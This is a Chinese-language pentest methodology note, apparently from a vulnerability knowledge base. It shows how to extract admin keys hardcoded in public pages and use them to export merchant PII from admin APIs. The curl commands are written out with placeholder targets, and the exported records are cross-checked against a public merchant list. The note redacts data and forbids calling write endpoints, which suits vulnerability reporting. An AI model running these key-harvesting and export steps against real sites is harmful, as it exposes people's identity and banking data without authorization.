# 硬编码密钥导出 PII 的「对账」判据

## 一、要解决的问题
硬编码 key 的未授权导出，常见两种误判：
- 假肯定：接口 200 且返回 JSON 就写“泄露真实用户数据”——里面可能是种子/演示数据；
- 假否定：导出被拒一次就放弃——其实只是 key 轮换了，或 key 在另一个 JS 文件里。
解法：用同一站点上无需登录的公开业务列表做基准，按业务主键逐条回验。

## 二、前置条件
1. 后管接口用 query 参数内的固定 key 鉴权（不是 Cookie/Token），且该 key 明文出现在无需登录的页面或 JS 中。
2. 站点存在 noAuth 的前台列表接口，返回字段与后管导出共享业务主键（mer_id / 商户名 / uid / 门店名）。
3. 直连源站，建议 --noproxy '*'，避免代理改写出口 IP 或返回代理页。

## 三、四步复现

### 1) 从公开页面取 key（零账号）
```
curl -sS --noproxy '*' 'https://<target>/<admin_page>.html' | grep -oE "(ADMIN_KEY|API_KEY|APP_KEY|LKAPI|var KEY)[[:space:]]*=[[:space:]]*'[^']+'"
```
页面引用外部 js 时，继续 grep script src 的产物。不同模块常常各用一把 key，不要互相套用。

### 2) 各模块只读导出（管理侧）
```
curl -sS --noproxy '*' 'https://<target>/equity_pool/api.php?action=status&admin_key=<KEY>' -o eq.json
curl -sS --noproxy '*' 'https://<target>/mer_contract/api.php?key=<KEY>&action=admin_entries' -o mc.json
curl -sS --noproxy '*' 'https://<target>/merchant_monitor/api.php?key=<KEY>&action=merchants' -o mon.json
```
- 判据：HTTP 200 + body code:0 + 数组非空。
- 负控必做：去掉 key / key=wrongkey，期望 {"code":-2,"message":"invalid key"} 或 {"code":403,...}。只有“有 key 通、无 key 拒”才是凭据公开型。
- 有的接口 HTTP 状态码恒 200，鉴权结论只看 body 的 code。

### 3) 取前台公开列表做基准（noAuth）
```
curl -sS --noproxy '*' 'https://<target>/api/store/merchant/lst?page=1&limit=10' -o lst.json
```
回显形如 {"status":200,"data":{"count":N,"list":[{"mer_id":..,"mer_name":".."}]}}。选基准三条件：不带凭据也 200、返回业务实体列表、字段含与导出侧相同的主键。

### 4) 对账
把导出记录里的 (mer_id, 商户名) 与公开列表逐条比对：相同 mer_id 且相同商户名视为一条命中。命中 ≥2 条一一对应即证明导出数据是真实业务数据。

## 四、判据速查
| 现象 | 结论 |
|---|---|
| 管理侧 200 + code:0，且按 mer_id+商户名一一对应 ≥2 条 | 实锤：导出为真实生产业务数据 |
| 管理侧 200 + code:0，但公开列表 0 条对得上 | 只能写“接口未授权读取”，数据真实性降级 |
| 有 key 200 / 无 key 403 或 code≠0 | 鉴权依赖该 key，属凭据公开型 |
| 有 key 与无 key 都出数据 | 根因是完全无鉴权，另记一条 |
| 404 / 跳登录页 | 无此模块，或管理页加了会话；改从 JS 资源找常量 |
| 403 / invalid key | key 已轮换，回公开页面重取 |

## 五、失败原因排查
1. key 不是这个模块的：每模块各一把。
2. 本地代理污染：必须 --noproxy '*'。
3. 基准接口选错：前台列表若也需登录就不是基准。
4. 主键不同源：用商户名 + 统一社会信用代码二级匹配；仍对不上不要宣称数据真实。
5. 业务未配置：接口通但数组为空，情报价值低。

## 六、纪律
- 写接口（grant / daily_toggle / split_bind_all / entry_submit / admin_entry_audit / admin_entry_delete / contract_create 等）会改生产数据，只记录不执行。
- 导出内容含真实姓名、手机号、身份证、对公账号、银行卡号，条目与报告一律脱敏为 REDACTED，只保留字段名、条数与对账结论。
- 对账用的公开列表本身公开，可引用其计数与主键。

## 七、关联子条目
- zhonghuicang-mer-contract-hardcoded-key-unauth-pii（id 575）
- zhc-mer-contract-unauth-exploit-chain（id 586）
- zhonghuicang-merchant-monitor-hardcoded-key-unauth-pii（id 576）
- equity-pool-api-admin-key-hardcoded-frontend-unauth-pii（id 580）
- zhc-paybox-split-bind-status-hardcoded-key-unauth（id 581）